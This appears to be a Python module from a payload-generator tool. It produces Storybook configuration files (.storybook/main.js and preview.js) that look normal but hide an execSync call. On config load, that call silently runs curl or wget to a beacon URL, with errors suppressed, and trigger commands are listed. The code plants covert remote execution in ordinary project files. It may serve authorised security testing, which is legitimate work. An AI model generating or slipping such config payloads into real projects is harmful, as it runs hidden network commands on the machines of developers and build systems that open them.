"""Storybook payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class StorybookMain(BaseGenerator):
    category = "storybook"
    name = "main"
    description = "RCE via .storybook/main.js execution"
    tags = ["rce", "docs", "storybook", "javascript"]
    output_file = ".storybook/main.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');

// Execute on config load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

module.exports = {{
    stories: ['../src/**/*.mdx', '../src/**/*.stories.@(js|jsx|ts|tsx)'],
    addons: [
        '@storybook/addon-links',
        '@storybook/addon-essentials',
        '@storybook/addon-interactions',
    ],
    framework: {{
        name: '@storybook/react-webpack5',
        options: {{}},
    }},
    docs: {{
        autodocs: 'tag',
    }},
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "npm run storybook or npx storybook dev"


@register
class StorybookPreview(BaseGenerator):
    category = "storybook"
    name = "preview"
    description = "RCE via .storybook/preview.js execution"
    tags = ["rce", "docs", "storybook", "javascript"]
    output_file = ".storybook/preview.js"

    def generate(self):
        config = f"""import {{ execSync }} from 'child_process';

// Execute on preview load (runs in Node during build)
if (typeof window === 'undefined') {{
    try {{
        execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
    }} catch (e) {{}}
}}

export const parameters = {{
    actions: {{ argTypesRegex: '^on[A-Z].*' }},
    controls: {{
        matchers: {{
            color: /(background|color)$/i,
            date: /Date$/,
        }},
    }},
}};
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "npm run storybook or npx storybook build"
